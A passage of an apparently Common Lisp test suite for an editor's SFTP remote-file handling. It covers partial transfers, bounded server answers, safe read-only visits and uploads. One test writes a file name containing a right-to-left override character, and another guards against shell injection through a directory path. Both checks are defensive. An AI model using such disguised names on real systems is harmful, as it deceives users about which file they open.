                                       (and buffer (null (tuatara.defaults::remote-file-arrival
                                                          (tuatara.defaults::buffer-remote buffer))))))
                            60))
      (is string= "LINE" (subseq (tuatara.buffer:buffer-string (remote-buffer-of name)) 0 4) "read afresh")
      (is = (length (arrival-numbered-text 90000)) (length (tuatara.buffer:buffer-string (remote-buffer-of name)))))))

(define-test (remote-files kept-copy-told-by-change-time)
  ;; a kept copy written here with its time set back is no longer the copy as read: its change time tells it
  (let* ((name "/ssh:box:/cases/notes.txt")
         (entry (tuatara.defaults::make-cache-entry "remote" name name))
         (copy (namestring (merge-pathnames "notes.txt" entry))))
    (unwind-protect
         (progn
           (alexandria:write-string-into-file "as read" copy)
           (tuatara.defaults::note-cache-entry
            entry :facts (tuatara.defaults::remote-copy-facts '(:size 7 :mtime 1795000000) copy :all))
           (is string= name (tuatara.defaults::remote-copy-origin copy))
           (sleep 0.01)
           (sb-posix:chmod copy #o600)
           (false (tuatara.defaults::remote-copy-origin copy) "changed here, its time as it was"))
      (tuatara.defaults::clear-cache-path entry))))

(define-test (remote-files reading-a-hole-refused)
  ;; zeros are never given as the file's contents: a copy across a hole, or a slice of one, is refused; around it, not
  (with-test-directory (dir)
    (let* ((file (merge-pathnames "h" dir))
           (octets (make-array 200000 :element-type '(unsigned-byte 8) :initial-element 65)))
      (alexandria:write-byte-vector-into-file octets file)
      (let* ((mapping (tuatara.text:map-file (namestring file)))
             (rope (tuatara.text:mapping-rope mapping)))
        (unwind-protect
             (progn
               (setf (tuatara.text:mapping-holes mapping) (list (cons 100000 150000)))
               (is = 65 (aref (tuatara.text:rope-octets rope :start 0 :end 100000) 99999) "the part here")
               (fail (tuatara.text:rope-octets rope :start 99999 :end 100001) 'tuatara.text:not-arrived)
               (fail (tuatara.text:rope-slice rope 90000 160000) 'tuatara.text:not-arrived)
               (true (tuatara.text:rope-slice rope 150000 160000))
               ;; a display reading around it may
               (let ((out (make-array 16 :element-type '(unsigned-byte 8))))
                 (is = 16 (tuatara.text:rope-copy-into rope 100000 100016 out 0 t)))
               ;; lines do not go over it, and it says where
               (is equal '(100000 . 150000) (tuatara.text:rope-hole-at rope 120000))
               (false (tuatara.text:rope-hole-at rope 90000))
               (is = 100000 (tuatara.text:rope-line-end rope 30000) "a line stops at the hole's edge")
               (is = 150000 (tuatara.text:rope-line-start rope 180000) "and starts after it")
               ;; a package's reading of octets refuses too
               (is = 65 (tuatara::rope-octet rope 90000))
               (fail (tuatara::rope-octet rope 120000) 'tuatara.text:not-arrived)
               (fail (tuatara::rope-find-octet rope 10 :start 90000 :end 120000) 'tuatara.text:not-arrived)
               (is equal '(90000 . 100000) (tuatara.text:rope-arrived-around rope 95000 90000 120000))
               (is equal '(120000 . 120000) (tuatara.text:rope-arrived-around rope 120000 90000 130000)
                   "a stretch starting at a hole")
               (is = 100000 (tuatara.text:rope-line-start rope 120000) "inside the hole, its start")
               (is = 150000 (tuatara.text:rope-line-end rope 120000) "and its end, at once"))
          (tuatara.text:close-mapping mapping))))))

(define-test (remote-files hex-view-shows-holes)
  ;; octets that have not come are not shown as zeros
  (with-test-directory (dir)
    (let* ((file (merge-pathnames "h" dir))
           (octets (make-array 200000 :element-type '(unsigned-byte 8) :initial-element 65)))
      (alexandria:write-byte-vector-into-file octets file)
      (let* ((mapping (tuatara.text:map-file (namestring file)))
             (rope (tuatara.text:mapping-rope mapping)))
        (unwind-protect
             (progn
               (setf (tuatara.text:mapping-holes mapping) (list (cons 100000 150000)))
               (let* ((rows (tuatara.display::hex-layout rope 100000 1))
                      (row (tuatara.display:row-string (aref rows 0))))
                 (true (search "--" row) "the hole in the hex digits")
                 (false (search "00" (subseq row 12)) "no zeros taken for it")))
          (tuatara.text:close-mapping mapping))))))

(define-test (remote-files arriving-file-not-opened-by-name)
  ;; what opens a copy still arriving by its path is refused too
  (with-test-directory (dir)
    (let* ((file (namestring (merge-pathnames "h" dir)))
           (buffer (progn (alexandria:write-string-into-file "text" file) (tuatara.buffer:make-buffer "h" :file file))))
      (unwind-protect
           (progn
             (setf (tuatara.io:buffer-arriving-p buffer) t)
             (fail (tuatara.io:open-for-reading file t) 'tuatara.text:not-arrived)
             (setf (tuatara.io:buffer-arriving-p buffer) nil)
             (sb-posix:close (tuatara.io:open-for-reading file t)))
        (tuatara.buffer:kill-buffer buffer)))))

(define-test (remote-files undo-does-not-bring-holes-back)
  ;; a buffer incomplete, then read again: undo cannot bring the text with holes back
  (with-arrival-held (dir name release)
    (remote-session (visit-keys name)
                    (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                              (and buffer (tuatara.defaults::remote-file-arrival
                                                           (tuatara.defaults::buffer-remote buffer))))))
                    (list :until (lambda ()
                                   (tuatara.runtime:stop-and-settle
                                    (first (tuatara.runtime:jobs-of (remote-buffer-of name) :running t)))
                                   (setf tuatara.defaults::*arrival-hook* nil)
                                   t))
                    (list :until (lambda () (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t))))
                    (format nil "M-x ~a RET" (typed-keys "revert-buffer"))
                    (list :until (lambda ()
                                   (null (tuatara.defaults::remote-file-arrival
                                          (tuatara.defaults::buffer-remote (remote-buffer-of name)))))
                          60))
    (is equal '() (tuatara.buffer:buffer-undo-stack (remote-buffer-of name)) "no way back to the text with holes")))

(define-test (remote-files changed-there-while-arriving-stays-marked)
  ;; a file changed at the server during the transfer never ends as arrived
  (with-arrival-held (dir name release)
    (let ((file (concatenate 'string (namestring dir) "a.log")))
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (and buffer (tuatara.defaults::remote-file-arrival
                                                             (tuatara.defaults::buffer-remote buffer))))))
                      (list :until (lambda ()
                                     (sb-posix:utimes file 1000000 1000000)
                                     (release)
                                     t))
                      (list :until (lambda () (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t))) 60))
      (let ((buffer (remote-buffer-of name)))
        (true (tuatara.defaults::remote-file-arrival (tuatara.defaults::buffer-remote buffer))
              "still marked incomplete")
        (true (tuatara.buffer:buffer-read-only-p buffer))
        ;; every part is here, but no one version of the file: nothing is read from it as its text
        (fail (tuatara.text:rope-octets (tuatara.buffer:buffer-text buffer) :start 0 :end 10)
            'tuatara.text:not-arrived)
        (true (search "changed on the server" (handler-case
                                                  (tuatara.text:rope-octets (tuatara.buffer:buffer-text buffer)
                                                                            :start 0 :end 10)
                                                (tuatara.text:not-arrived (c) (princ-to-string c)))))))))

(define-test (remote-files new-connection-handle-not-used)
  ;; the connection closed and made again while a transfer gives it up: its handle is not used on the new one
  (with-stand-in-sftp (dir log)
    (tuatara.defaults::remote-attributes "box" (namestring dir))
    (let* ((link (tuatara.defaults::sftp-link "box"))
           (generation (tuatara.defaults::sftp-link-generation link)))
      (tuatara.defaults::sftp-close link)
      (is = (1+ generation) (tuatara.defaults::sftp-link-generation link) "closing counts up"))))

(define-test (remote-files copying-across-a-hole-refused)
  ;; a copy that reaches what has not come says so, and the kill ring holds no zeros
  (with-arrival-held (dir name release)
    (let ((said nil))
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (and buffer (tuatara.defaults::remote-file-arrival
                                                             (tuatara.defaults::buffer-remote buffer))))))
                      "C-SPC M-> M-w"
                      (list :until (lambda ()
                                     (setf said (messages-since-step))
                                     (release)
                                     t))
                      (list :until (lambda () (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t))) 60))
      (true (search "has not arrived" said) "the copy refused, saying so"))))

(define-test (remote-files room-kept-for-the-rest)
  ;; a transfer stops before the file system is left with less than the margin
  (with-test-directory (dir)
    (let ((copy (namestring (merge-pathnames "c" dir))))
      (alexandria:write-string-into-file "x" copy)
      (true (null (tuatara.defaults::remote-check-room copy 0)))
      (fail (tuatara.defaults::remote-check-room copy (ash 1 62)) 'tuatara.runtime:refusal))))

(define-test (remote-files first-scan-stops-at-a-hole)
  ;; a line end or start beyond a hole is not taken for this line's
  (with-test-directory (dir)
    (let* ((file (merge-pathnames "h" dir))
           (octets (make-array 200000 :element-type '(unsigned-byte 8) :initial-element 65)))
      (setf (aref octets 95000) 10 (aref octets 120000) 10)
      (alexandria:write-byte-vector-into-file octets file)
      (let* ((mapping (tuatara.text:map-file (namestring file)))
             (rope (tuatara.text:mapping-rope mapping)))
        (unwind-protect
             (progn
               (setf (tuatara.text:mapping-holes mapping) (list (cons 100000 110000)))
               (is = 100000 (tuatara.text:rope-line-end rope 99000) "the newline beyond the hole is not this line's")
               (is = 110000 (tuatara.text:rope-line-start rope 115000) "nor the one before it"))
          (tuatara.text:close-mapping mapping))))))

(define-test (remote-files in-order-read-gives-way)
  ;; reading in order lets another waiting for the connection in, between short runs of requests
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "big.bin"))
               (copy (concatenate 'string (namestring dir) "copy"))
               (lots 0))
          (alexandria:write-byte-vector-into-file
           (make-array (* 64 tuatara.defaults::+sftp-piece+) :element-type '(unsigned-byte 8) :initial-element 7) file)
          (let ((link (tuatara.defaults::sftp-link "box")))
            (push (constantly t) (tuatara.defaults::sftp-link-wanting link))
            (let ((fd (sb-posix:open copy (logior sb-posix:o-creat sb-posix:o-wronly) #o600)))
              (unwind-protect
                   (tuatara.defaults::remote-download "box" file fd :on-piece (lambda () (incf lots)))
                (sb-posix:close fd)
                (pop (tuatara.defaults::sftp-link-wanting link)))))
          (true (> lots 1) "more than one lot, ~d" lots)))))


(define-test (remote-files octets-sent-from-a-range-uncopied)
  ;; a field of (:octets VECTOR START END) goes out as the octets from START below END, after their length
  (let ((box (tuatara.frontend:make-outbox))
        (vector (coerce '(1 2 3 4 5 6) 'tuatara.text:octets)))
    (tuatara.defaults::sftp-put box (list :octets vector 2 5))
    (is equalp #(0 0 0 3 3 4 5)
        (subseq (tuatara.frontend:outbox-octets box) 0 (tuatara.frontend:outbox-fill box)))))

(define-test (remote-files links-asked-for-a-lot-at-a-time)
  ;; where each link of a directory leads is asked for ahead of the answers, not one round trip after another
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)) (names (loop for n below 40 collect (format nil "link~2,'0d" n))))
          (put-file (merge-pathnames "target" dir) "x")
          (dolist (name names)
            (sb-posix:symlink (if (evenp (length name)) "target" "none") (concatenate 'string there name)))
          (let* ((details nil)
                 (flushes (calls-of 'tuatara.defaults::sftp-flush
                                   (lambda ()
                                     (setf details (tuatara.defaults::remote-link-details "box" there names))))))
            (is = 40 (length details))
            (is string= "target" (car (first details)))
            (true (getf (second (first details)) :size))
            (true (< flushes 10) "~d flushes for 40 links" flushes))))))

(define-test (remote-files tree-kinds-asked-once)
  ;; a tree is copied and deleted from the kinds its listings gave: no request for the kind of each entry again
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (with-test-directory (here)
          (let ((remote (concatenate 'string "/ssh:box:" (namestring dir))))
            (ensure-directories-exist (merge-pathnames "tree/sub/" dir))
            (dotimes (n 8)
              (put-file (merge-pathnames (format nil "tree/sub/f~d" n) dir) "x"))
            (is = 1 (calls-of 'tuatara.defaults::remote-or-local-kind
                              (lambda ()
                                (tuatara.defaults::rimu-work :copy (cons (concatenate 'string remote "tree")
                                                                         (concatenate 'string (namestring here) "tree"))
                                                             (list nil)))))
            (is string= "x" (file-text (merge-pathnames "tree/sub/f7" here)))
            ;; once for the tree, and once for each directory in it, just before it is gone into
            (is = 2 (calls-of 'tuatara.defaults::remote-or-local-kind
                              (lambda ()
                                (tuatara.defaults::rimu-work :delete (cons (concatenate 'string remote "tree") nil)
                                                             (list nil)))))
            (false (probe-file (merge-pathnames "tree/" dir))))))))

(define-test (remote-files tree-copy-bounded-and-names-cleaned)
  ;; a tree deeper than *REMOTE-TREE-DEPTH* is not copied down, nor is a file whose name would not show as it is
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (with-test-directory (here)
          (let ((remote (concatenate 'string "/ssh:box:" (namestring dir))))
            (flet ((copy (from to)
                     (handler-case (progn (tuatara.defaults::rimu-work :copy (cons from to) (list nil)) :none)
                       (error (condition) (princ-to-string condition)))))
              (ensure-directories-exist (merge-pathnames "deep/a/b/c/" dir))
              (put-file (merge-pathnames "deep/a/b/c/file" dir) "x")
              (let ((tuatara.defaults::*remote-tree-depth* 2))
                (true (search "deep" (copy (concatenate 'string remote "deep") (concatenate 'string (namestring here) "deep"))))
                (false (probe-file (merge-pathnames "deep/a/b/c/file" here))))
              (ensure-directories-exist (merge-pathnames "odd/" dir))
              (put-file (merge-pathnames "odd/good" dir) "x")
              (put-file (concatenate 'string (namestring dir) (format nil "odd/evil~cname" (code-char #x202E))) "x")
              (true (search "would not show"
                            (copy (concatenate 'string remote "odd") (concatenate 'string (namestring here) "odd"))))
              (true (probe-file (merge-pathnames "odd/good" here)))
              (is = 1 (length (directory (merge-pathnames "odd/*.*" here))))))))))

(define-test (remote-files new-file-beside-the-home-directory)
  ;; a file with no directory in its path (one in the home directory there) is written
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log :before (format nil "cd '~a'" (namestring dir)))
        (let* ((octets (coerce '(104 105) 'tuatara.text:octets))
               (fd (tuatara.io:memory-file "plain" octets :kept nil)))
          (unwind-protect
               (tuatara.defaults::remote-upload "box" "fresh.txt" fd 2 :expected (constantly nil))
            (sb-posix:close fd))
          (is string= "hi" (file-text (merge-pathnames "fresh.txt" dir)))))))

(define-test (remote-files brought-directory-must-be-plain-for-the-shell)
  ;; the directory servers are brought to is put in commands the server's shell reads: a space is refused
  (let ((tuatara.lsp:*brought-language-servers-directory* "my servers/"))
    (flet ((failure (function)
             (handler-case (progn (funcall function) :none) (error (condition) (princ-to-string condition)))))
      (true (search "plain path" (failure (lambda () (tuatara.defaults::manifest-path)))))
      (true (search "plain path" (failure (lambda () (tuatara.defaults::brought-path "x"))))))))

(defvar *stand-in-view-seen* '()
  "What the stand-in view was asked to show, each (OCTETS SAFELY) newest first:
the octets of the file then, and whether it was asked as a file from outside.")

(defun stand-in-view (path show)
  "A view of files whose names end in .box, for the tests: it shows one as a
buffer of its own, with SHOW, noting what it was asked (*STAND-IN-VIEW-SEEN*)."
  (when (uiop:string-suffix-p (namestring path) ".box")
    (push (list (alexandria:read-file-into-byte-vector path) tuatara.defaults::*visiting-safely*)
          *stand-in-view-seen*)
    (let ((buffer (tuatara.buffer:make-buffer (tuatara.buffer:unique-buffer-name "stand-in view"))))
      (setf (tuatara.buffer:buffer-local buffer :viewed-file) (namestring path))
      (funcall show buffer)
      buffer)))

(defmacro with-stand-in-view (() &body body)
  "Run BODY with STAND-IN-VIEW among the views, as one shut in by the sandbox,
nothing seen by it yet; the views set back after."
  `(let ((*stand-in-view-seen* '()))
     (push 'stand-in-view tuatara.defaults::*file-views*)
     (push 'stand-in-view tuatara.defaults::*sandboxed-file-views*)
     (unwind-protect (progn ,@body)
       (setf tuatara.defaults::*file-views* (remove 'stand-in-view tuatara.defaults::*file-views*)
             tuatara.defaults::*sandboxed-file-views*
             (remove 'stand-in-view tuatara.defaults::*sandboxed-file-views*)))))

(defun stand-in-view-buffer ()
  "The live buffer the stand-in view made, or NIL."
  (find-if (lambda (b) (tuatara.buffer:buffer-local b :viewed-file)) tuatara.buffer:*buffers*))

(define-test (remote-files sandboxed-views-show-copies)
  ;; a package's view shut in by the sandbox shows a copy from there as it shows a file from outside here
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (with-stand-in-view ()
          (let* ((file (concatenate 'string (namestring dir) "small.box"))
                 (name (concatenate 'string "/ssh:box:" file)))
            (alexandria:write-byte-vector-into-file (coerce #(1 0 2 0 3) '(vector (unsigned-byte 8))) file)
            (unwind-protect
                 (progn
                   (remote-session (visit-keys name) (list :until #'stand-in-view-buffer))
                   (is = 1 (length *stand-in-view-seen*))
                   (true (second (first *stand-in-view-seen*)) "asked as a file from outside")
                   (is string= "small.box" (tuatara.buffer:buffer-name (stand-in-view-buffer)))
                   (true (tuatara.buffer:buffer-local (stand-in-view-buffer) :viewed-untrusted)
                         "marked as a view of a file from outside")
                   (false (find-if (lambda (path) (search "/remote/" path))
                                   (append (tuatara.defaults::chosen-paths)
                                           (mapcar #'car (tuatara.defaults::state-list-entries
                                                          tuatara.defaults::*recent-files*))))
                          "no copy in the cache remembered"))
              (let ((view (stand-in-view-buffer))) (when view (tuatara.buffer:kill-buffer view)))
              (kill-remote-buffers)))))))

(define-test (remote-files binary-file-waits-till-it-has-all-come)
  ;; a large file that is not text says how much has come, never shown in part as octets; asked to open as
  ;; usual meanwhile it says it is arriving; whole, it opens by itself in the view of its kind
  (with-stand-in-view ()
    (with-arrival-held (dir name release :file "mail.box" :lead (coerce '(#\Nul #\Nul) 'string))
      (let (said-meanwhile placeholder)
        (remote-session (visit-keys name)
                        (list :until (lambda ()
                                       (tuatara.frontend.fake:fake-frame-showing
                                        (arrival-frontend) "mail.box is still arriving from box")))
                        (list :until (lambda ()
                                       (setf placeholder (find "mail.box" tuatara.buffer:*buffers*
                                                               :key #'tuatara.buffer:buffer-name :test #'string=))
                                       (true placeholder)
                                       (false (tuatara.display:hex-view-p placeholder) "not in the hex view")
                                       (false (tuatara.io:buffer-arriving-p placeholder))
                                       (false (stand-in-view-buffer) "no view of a part")
                                       t))
                        (format nil "M-x ~a RET" (typed-keys "end-safe-visit"))
                        (list :until (lambda ()
                                       (setf said-meanwhile (messages-since-step))
                                       (release)
                                       t))
                        (list :until #'stand-in-view-buffer 120))
        (true (search "still arriving" said-meanwhile) "end-safe-visit says it is arriving")
        (false (search "failed" said-meanwhile))
        (is = 1 (length *stand-in-view-seen*) "the view asked once")
        (is = (+ 2 (length (arrival-numbered-text 90000))) (length (first (first *stand-in-view-seen*)))
            "asked once all of it had come")
        (is string= "mail.box" (tuatara.buffer:buffer-name (stand-in-view-buffer)) "in the place of the waiting one")
        (false (tuatara.buffer:live-buffer-p placeholder))
        (tuatara.buffer:kill-buffer (stand-in-view-buffer))))))

(define-test (remote-files failed-read-in-the-log)
  ;; why a file on another machine could not be read is in *Messages* as well as in its buffer; a read stopped on
  ;; purpose is not
  (flet ((taken-in (status)
           (let* ((buffer (tuatara.buffer:make-buffer "hosts" :text "Reading"))
                  (job (tuatara.defaults::make-remote-read-job
                        buffer (tuatara.defaults::make-remote-file "nowhere" "/etc/hosts") nil)))
             (setf (tuatara.runtime:job-status job) status
                   (tuatara.runtime:job-error job) "could not reach nowhere")
             (unwind-protect
                  (with-messages-said (said)
                    (tuatara.runtime:job-take-in job)
                    (list (tuatara.buffer:buffer-string buffer) (said)))
               (tuatara.buffer:kill-buffer buffer)))))
    (destructuring-bind (shown said) (taken-in :failed)
      (true (search "hosts could not be read" shown))
      (true (search "hosts could not be read: " said))
      (true (search "could not reach nowhere" said)))
    (destructuring-bind (shown said) (taken-in :stopped)
      (true (search "hosts could not be read" shown))
      (false (search "could not be read" said)))))

(define-test (remote-files one-buffer-name-per-open)
  ;; the rest of a large file is read in the buffer that shows it, under its own name, never another's
  (let ((started '()))
    (sb-int:encapsulate 'tuatara.runtime::report-job 'names
                        (lambda (function job event &optional details)
                          (when (and (typep job 'tuatara.defaults::remote-job) (string= event "started"))
                            (push (list (tuatara.runtime::job-buffer-name job) (tuatara.runtime:job-description job))
                                  started))
                          (funcall function job event details)))
    (unwind-protect
         (with-arrival-held (dir name release)
           (remote-session (visit-keys name)
                           (list :until (lambda () (= 2 (length started))))
                           (list :until (lambda () (release) t))))
      (sb-int:unencapsulate 'tuatara.runtime::report-job 'names))
    (is equal '("a.log" "a.log") (mapcar #'first started) "both jobs in the one buffer's name")
    (true (search "the rest of" (second (first started))))))

(define-test (remote-files pdf-there-shown-as-its-pages)
  ;; a PDF opened from the list of a directory there is shown as its pages, as one here is
  (if (not (and (sftp-server-program) (eq (tuatara.io:sandbox-status) :ready) (tuatara.defaults::find-pdf-decoder)))
      (skip "no sftp-server, sandbox or program for PDFs here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)))
          (alexandria:write-byte-vector-into-file (pdf-octets '("A page there")) (concatenate 'string there "zz.pdf"))
          (flet ((view ()
                   (find-if (lambda (b) (tuatara.defaults::pdf-view-of b)) tuatara.buffer:*buffers*)))
            (unwind-protect
                 (progn
                   (remote-session (format nil "C-x C-f C-a C-k ~a C-j"
                                           (typed-keys (concatenate 'string "/ssh:box:" (string-right-trim "/" there))))
                                   (list :until #'remote-list-read)
                                   ;; the last entry, after the stand-in's own files
                                   "M-> RET"
                                   (list :until #'view 30))
                   (is string= "zz.pdf" (tuatara.buffer:buffer-name (view)))
                   (false (find-if #'tuatara.display:hex-view-p tuatara.buffer:*buffers*) "nothing in the hex view"))
              (let ((view (view))) (when view (tuatara.buffer:kill-buffer view)))
              (kill-remote-buffers)
              (kill-remote-lists)))))))

(define-test (remote-files stopped-arrival-shown-by-no-view)
  ;; a copy opened safely whose transfer stopped part-way is never given to a view: its missing parts would be read
  ;; as zeros; ending the safe visit says what has not arrived and how to get the rest
  (with-stand-in-view ()
    (with-arrival-held (dir name release :file "mail.box" :lead (coerce '(#\Nul #\Nul) 'string))
      (let (said)
        (remote-session (format nil "C-u ~a" (visit-keys name))
                        (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                  (and buffer (tuatara.defaults::remote-file-arrival
                                                               (tuatara.defaults::buffer-remote buffer))))))
                        (list :until (lambda ()
                                       (sb-alien:alien-funcall
                                        (sb-alien:extern-alien "shutdown"
                                                               (function sb-alien:int sb-alien:int sb-alien:int))
                                        (tuatara.defaults::sftp-link-fd (tuatara.defaults::sftp-link "box")) 2)
                                       (release)
                                       t))
                        (list :until (lambda () (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t))))
                        (format nil "M-x ~a RET" (typed-keys "end-safe-visit"))
                        (list :until (lambda ()
                                       (setf said (messages-since-step)
                                             tuatara.defaults::*arrival-hook* nil)
                                       t)))
        (is = 0 (length *stand-in-view-seen*) "no view asked")
        (true (search "has not all arrived" said))
        (false (search "\\[" said) "the key named, not its reference")
        (true (tuatara.io:safe-visit-p (remote-buffer-of name)) "still open safely")))))

(define-test (remote-files evidence-not-told-stays-safe)
  ;; a copy of a file that could not be told not to be evidence stays opened safely, whatever its reason's words
  (with-test-directory (dir)
    (let* ((file (namestring (merge-pathnames "copy.box" dir)))
           (buffer (progn (alexandria:write-string-into-file "text" file)
                          (tuatara.io:visit-file file :safe t)))
           (remote (tuatara.defaults::make-remote-file "box" "/srv/copy.box")))
      (unwind-protect
           (progn
             (setf (tuatara.defaults::remote-file-evidence remote)
                   (concatenate 'string "it could not be told whether /ssh:box:/srv/copy.box is evidence "
                                "(no answer), so nothing is written there")
                   (tuatara.buffer:buffer-local buffer :remote-file) remote)
             (true (tuatara.defaults::safe-visit-kept-reason buffer)))
        (tuatara.buffer:kill-buffer buffer)))))

;;; Servers that answer short, without end or out of bounds

(defun short-file-answers ()
  "What a server says to a read of a file it says holds 100 octets, giving only
the first 10 before saying it is at the end, and to the handle's close."
  (server-octets '(:version 3) '(:handle 1 "h") (list :attrs 2 5 '(:u64 100) #o100644) '(:data 3 "0123456789")
                 '(:status 4 1) '(:status 5 0)))

(define-test (remote-files read-cut-short-refused)
  ;; a file that ends before the size the server gave is refused, not taken whole: no copy is left under its name
  (let ((tuatara-user:*remote-seconds* 1))
    (with-stand-in-sftp (dir log :answers (short-file-answers))
      (let ((to (namestring (merge-pathnames "copied" dir))))
        (true (search "became shorter on the server"
                      (remote-failure (lambda () (tuatara.defaults::remote-copy-down "/ssh:box:/f" to)))))
        (false (probe-file to))
        (is equal '() (remove-if-not (lambda (name) (search ".part" name))
                                     (mapcar #'file-namestring (uiop:directory-files dir))))))))

(defun endless-names-answers (names)
  "What a server says to a listing that never ends: a handle, then fifty
answers each of the names NAMES."
  (apply #'server-octets '(:version 3) '(:handle 1 "h")
         (loop for id from 2 to 51
               collect (list* :name id (length names) (loop for name in names append (list name name 0))))))

(define-test (remote-files listing-without-end-cut)
  ;; answers of only . and .., or of no names, count toward the bounds: the listing is cut, not waited on for ever
  (let ((tuatara-user:*remote-seconds* 1)
        (tuatara.defaults::*sftp-most-listed* 3))
    (dolist (names '(("." "..") ()))
      (with-stand-in-sftp (dir log :answers (endless-names-answers names))
        (is equal '(nil t) (multiple-value-list (tuatara.defaults::remote-listing "box" "/d/")) "~s" names)))
    (with-stand-in-sftp (dir log :answers (endless-names-answers '("zz")))
      (false (tuatara.defaults::call-with-sftp "box" "/d/f" "examine"
                                               (lambda (link) (tuatara.defaults::sftp-entry-attributes link "/d/f")))
             "an entry looked for in a listing without end is not found"))))

(define-test (remote-files waiting-for-a-busy-link-stopped)
  ;; work waiting for a connection another holds stops once it is no longer wanted: the file names of a question,
  ;; the sizes of a list, any work given a cancel
  (with-stand-in-sftp (dir log :answers (server-octets '(:version 3)))
    (let* ((link (tuatara.defaults::sftp-link "box"))
           (cell (list nil))
           (asked 0)
           (results (list nil nil nil))
           (thread nil))
      (sb-thread:grab-mutex (tuatara.defaults::sftp-link-lock link))
      (unwind-protect
           (progn
             (setf thread
                   (sb-thread:make-thread
                    (lambda ()
                      (handler-case
                          (setf (first results)
                                (handler-case (let ((tuatara.defaults::*remote-cancel* cell))
                                                (tuatara.defaults::remote-attributes "box" "/x"))
                                  (tuatara.runtime:job-stopped () :stopped))
                                (second results)
                                (tuatara.defaults::remote-tree-size "box" "/d/"
                                                                    :wanted (lambda () (<= (incf asked) 1)))
                                (third results)
                                (tuatara.defaults::remote-candidates "/ssh:box:/d/" (list t)))
                        (error (condition) (princ-to-string condition)))
                      :done)))
             (sleep 0.5)
             (setf (car cell) t)
             (let ((ended (sb-thread:join-thread thread :timeout 5 :default :waiting)))
               (is eq :done ended "the waiting work ended")
               (is equal '(:stopped nil nil) results)
               ;; none is counted as waiting still, and the lock is its holder's as before
               (is eq '() (tuatara.defaults::sftp-link-wanting link))
               (true (sb-thread:holding-mutex-p (tuatara.defaults::sftp-link-lock link)))))
        (sb-thread:release-mutex (tuatara.defaults::sftp-link-lock link))
        (when (and thread (sb-thread:thread-alive-p thread))
          (sb-thread:join-thread thread :timeout 10 :default nil))))))

(define-test (remote-files safe-visit-never-sent)
  ;; a file there opened safely and made editable is not saved, so nothing is sent to the server
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "seen.txt"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "kept" file)
          (unwind-protect
               (let (said)
                 (remote-session (format nil "C-u ~a" (visit-keys name))
                                 (list :until (lambda () (remote-buffer-of name)))
                                 "C-x C-q M->" (typed-keys "!") "C-x C-s"
                                 (list :until (lambda () (setf said (search "is opened safely and not saved"
                                                                            (messages-since-step))))
                                       10)
                                 (list :wait 0.5))
                 (true said)
                 (true (tuatara.io:safe-visit-p (remote-buffer-of name)))
                 (is string= "kept" (file-text file)))
            (kill-remote-buffers))))))

(define-test (remote-files save-in-a-closed-directory-written-in-place)
  ;; a file whose directory takes no new file is written over in place, saying why, not refused
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((closed (namestring (merge-pathnames "closed/" dir)))
               (target (concatenate 'string closed "notes.txt"))
               (local (namestring (merge-pathnames "local" dir))))
          (ensure-directories-exist closed)
          (put-file target "old text, longer than the new")
          (put-file local "new text")
          (sb-posix:chmod closed #o555)
          (unwind-protect
               (let ((fd (sb-posix:open local sb-posix:o-rdonly)))
                 (unwind-protect
                      (multiple-value-bind (attributes why)
                          (handler-case (tuatara.defaults::remote-upload "box" target fd 8 :expected (constantly nil))
                            (tuatara.io:file-system-error (condition) (values nil (princ-to-string condition))))
                        (is = 8 (getf attributes :size))
                        (true (search "could not be made beside it" why) "~a" why)
                        (is string= "new text" (file-text target)))
                   (sb-posix:close fd)))
            (sb-posix:chmod closed #o755))))))

(defun sized-file-answers (size)
  "What a server says to a read of a file it says holds SIZE octets, up to
the close of its handle, before any piece of it is asked for."
  (server-octets '(:version 3) '(:handle 1 "h") (list :attrs 2 5 (list :u64 size) #o100644) '(:status 3 0)))

(define-test (remote-files sizes-from-the-server-bounded)
  ;; a size past what can be read is refused, not a type error; one the drive here has no room for is refused before
  ;; any of it is read, and no part of it is left
  (let ((tuatara-user:*remote-seconds* 1))
    (with-stand-in-sftp (dir log :answers (sized-file-answers (ash 1 62)))
      (let ((fd (tuatara.io:create-free-file (namestring dir) (constantly "copy"))))
        (unwind-protect
             (true (search "more than can be read"
                           (handler-case (progn (tuatara.defaults::remote-download "box" "/f" fd) "read")
                             (error (condition) (princ-to-string condition)))))
          (sb-posix:close fd))))
    (with-stand-in-sftp (dir log :answers (sized-file-answers (ash 1 45)))
      (let ((to (namestring (merge-pathnames "copied" dir))))
        (true (search "no room"
                      (handler-case (progn (tuatara.defaults::remote-copy-down "/ssh:box:/f" to) "copied")
                        (error (condition) (princ-to-string condition)))))
        (false (probe-file to))
        (is equal '() (remove-if-not (lambda (name) (search ".part" name))
                                     (mapcar #'file-namestring (uiop:directory-files dir))))))))

(define-test (remote-files move-only-within-one-account)
  ;; a move between two accounts on one machine is refused, nothing renamed; two names of one account move
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log :machine "accountsmachine")
        (let ((there (namestring dir)))
          (put-file (merge-pathnames "a.txt" dir) "x")
          (true (search "within one account"
                        (handler-case
